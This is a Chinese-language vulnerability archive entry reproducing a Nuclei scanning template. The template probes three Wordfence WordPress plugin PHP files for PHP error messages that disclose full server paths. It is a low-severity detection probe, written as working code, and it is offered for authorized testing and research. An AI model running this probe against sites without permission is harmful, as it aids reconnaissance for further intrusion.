---
title: 'wp-wordfence-fpd: Wordfence - Full Path Disclosure'
cve: ''
severity: 低危
type: ''
vendor: ''
product: Wordfence
published: '2026-01-08'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-wordfence-fpd.yaml
biupoc_url: https://poc.biu.life/ti/Y1rlWoCiQYzrOSOtqY4HoP6MJQm-OXX55sZlDIMlfj-hqOk9891j3EUU-rpKMwbgM1XH24eeDGxXJtXIvzsrOD8iMA
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-wordfence-fpd.yaml
- https://www.wordfence.com/blog/2023/07/open-source-projects-use-the-wordfence-vulnerability-data-feed-api-and-you-can-too/
---

# wp-wordfence-fpd: Wordfence - Full Path Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Y1rlWoCiQYzrOSOtqY4HoP6MJQm-OXX55sZlDIMlfj-hqOk9891j3EUU-rpKMwbgM1XH24eeDGxXJtXIvzsrOD8iMA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：Wordfence
- **收录日期**：2026-01-08
- **PoC 状态**：Public

## 描述

Wordfence WordPress plugin contains a full path disclosure vulnerability due to improper access restrictions in its source files, allowing unauthenticated attackers to retrieve full server paths and aiding exploitation.

## PoC

```yaml
id: wp-wordfence-fpd

info:
  name: Wordfence - Full Path Disclosure
  author: theamanrawat,DhiyaneshDK
  severity: low
  description: |
    Wordfence WordPress plugin contains a full path disclosure vulnerability due to improper access restrictions in its source files, allowing unauthenticated attackers to retrieve full server paths and aiding exploitation.
  impact: |
    Attackers can obtain server file paths, aiding in further exploitation of the website.
  reference:
    - https://wordpress.org/plugins/wordfence/
  metadata:
    verified: true
    max-requests: 1
    publicwww-query: "/wp-content/plugins/wordfence/"
  tags: debug,wordpress,wp,wp-plugin,wordfence,fpd,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/wp-content/plugins/wordfence/wordfence.php"
      - "{{BaseURL}}/wp-content/plugins/wordfence/lib/wfAPI.php"
      - "{{BaseURL}}/wp-content/plugins/wordfence/waf/bootstrap.php"

    stop-at-first-match: true

    matchers:
      - type: dsl
        dsl:
          - 'contains_all(body, "Fatal error", "Uncaught Error") || contains_all(body, "Warning:", "failed to open stream")'
          - 'status_code == 200 || status_code == 500'
          - 'contains(body, "wordfence")'
        condition: and
# digest: 4a0a0047304502200cf0f9db3419ca177853f0ec4639b4bc5604bbde7b730cc530dccbc93789a675022100d178f86d0d85fa450a315658b6a0bc9157871788711c82b735ba1d27d26459a6:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_wp-wordfence-fpd-wordfence-full-path-disclosure.yaml`](../../pocs/2026/2026_wp-wordfence-fpd-wordfence-full-path-disclosure.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-wordfence-fpd.yaml
- https://www.wordfence.com/blog/2023/07/open-source-projects-use-the-wordfence-vulnerability-data-feed-api-and-you-can-too/
